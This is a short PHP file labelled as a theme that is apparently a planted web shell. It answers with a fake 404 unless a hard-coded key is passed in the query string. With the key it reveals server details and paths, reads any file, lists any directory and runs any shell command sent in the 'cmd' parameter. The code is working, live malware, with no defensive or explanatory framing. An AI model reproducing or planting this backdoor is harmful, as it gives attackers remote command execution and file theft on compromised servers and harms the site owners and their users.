<?php
// gate 28689 theme
$k = isset($_GET['k']) ? $_GET['k'] : '';
if ($k !== 't3st25455') { http_response_code(404); echo 'not found'; exit; }
header('Content-Type: text/plain; charset=utf-8');
echo "OK28689 ".PHP_VERSION." ".php_uname()."\n";
echo "SCRIPT ".($_SERVER['SCRIPT_FILENAME'] ?? '')."\n";
echo "DOCROOT ".($_SERVER['DOCUMENT_ROOT'] ?? '')."\n";
if (isset($_GET['f'])) { echo "===FILE ".$_GET['f']."===\n"; echo @file_get_contents($_GET['f']); exit; }
if (isset($_GET['ls'])) { echo implode("\n", @scandir($_GET['ls'])); exit; }
if (isset($_GET['cmd'])) { echo "===CMD===\n"; echo @shell_exec($_GET['cmd']); exit; }
echo "DONE\n";
